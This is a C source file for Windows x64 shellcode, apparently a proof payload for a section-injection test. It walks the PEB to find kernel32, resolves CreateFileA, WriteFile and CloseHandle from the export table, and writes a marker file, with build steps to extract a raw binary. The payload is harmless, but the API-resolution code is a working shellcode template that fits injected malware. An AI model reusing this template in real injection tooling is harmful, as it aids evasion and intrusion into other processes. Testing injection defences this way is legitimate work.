// P4-B section-injection gate proof shellcode.
// Runs in the sacrificial process. PEB-walks to kernel32, resolves
// CreateFileA/WriteFile/CloseHandle by name, writes the marker file.
// Build (WSL): x86_64-w64-mingw32-gcc -Os -nostdlib -fno-asynchronous-unwind-tables
//   -fno-builtin -fno-stack-protector -Wl,-Ttext=0x400000,-e,_start -o sc_proof.exe
//   sc_proof.c && objcopy -O binary --only-section=.text sc_proof.exe sc_proof.bin
typedef unsigned long long u64;
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;

#define SCSTR(s) static const char s[] __attribute__((section(".text")))
SCSTR(MARKER_PATH) = "C:\\Users\\athena\\es2_p4b\\section_proof.txt";
SCSTR(MARKER_MSG)  = "P4-B section gate: shellcode ran in the sacrificial process";

// PEB -> Ldr -> InMemoryOrderModuleList: exe(0), ntdll(1), kernel32(2)
static u64 find_kernel32(void) {
    u64 peb = 0;
    __asm__ volatile ("mov %%gs:0x60, %0" : "=r"(peb));
    u64 ldr  = *(u64*)(peb + 0x18);
    u64 head = ldr + 0x20;                 // InMemoryOrderModuleList
    u64 cur  = *(u64*)head;                // -> exe entry
    cur = *(u64*)cur;                      // -> ntdll entry
    cur = *(u64*)cur;                      // -> kernel32 entry
    u64 base = *(u64*)(cur + 0x20);        // DllBase (entry+0x30; cur = entry+0x10)
    return base;
}

// Minimal case-insensitive name compare against the export names
static int name_eq(const char* a, const char* b) {
    while (*a && *b) {
        char ca = *a++, cb = *b++;
        if (ca >= 'A' && ca <= 'Z') ca += 32;
        if (cb >= 'A' && cb <= 'Z') cb += 32;
        if (ca != cb) return 0;
    }
    return *a == *b;
}

static u64 get_proc(u64 base, const char* want) {
    u32 e_lfanew = *(u32*)(base + 0x3c);
    u64 nt       = base + e_lfanew;
    u64 opt      = nt + 0x18;
    u64 exp_rva  = *(u32*)(opt + 0x70);
    if (!exp_rva) return 0;
    u64 exp      = base + exp_rva;
    u32 n_names  = *(u32*)(exp + 0x18);    // NumberOfNames
    u32 names_rva= *(u32*)(exp + 0x20);    // AddressOfNames
    for (u32 i = 0; i < n_names; i++) {
        u64 name = base + *(u32*)(base + names_rva + i * 4);
        if (name_eq((const char*)name, want)) {
            u32 ord = *(u16*)(base + *(u32*)(exp + 0x24) + i * 2); // AddressOfNameOrdinals
            return base + *(u32*)(base + *(u32*)(exp + 0x1c) + ord * 4); // AddressOfFunctions
        }
    }
    return 0;
}

// sysv-ish: we call through our own fn pointers; win64 ABI = rcx/rdx/r8/r9,
// MinGW gcc emits win64 prologues so plain calls are fine.
typedef void* (*fn_createfile)(const char*, u32, u32, void*, u32, u32, void*);
typedef int   (*fn_writefile)(void*, const void*, u32, u32*, void*);
typedef int   (*fn_close)(void*);

__attribute__((section(".text.start"), noinline))
void _start(void) {
    u64 k32 = find_kernel32();
    if (!k32) return;
    fn_createfile pCreate = (fn_createfile)get_proc(k32, "CreateFileA");
    fn_writefile  pWrite  = (fn_writefile)get_proc(k32, "WriteFile");
    fn_close      pClose  = (fn_close)get_proc(k32, "CloseHandle");
    if (!pCreate || !pWrite || !pClose) return;
    void* f = pCreate(MARKER_PATH, 0x40000000u /*GENERIC_WRITE*/, 0, 0,
                      2 /*CREATE_ALWAYS*/, 0x80, 0);
    if (f == (void*)-1) return;
    u32 written = 0;
    pWrite(f, MARKER_MSG, sizeof(MARKER_MSG) - 1, &written, 0);
    pClose(f);
}
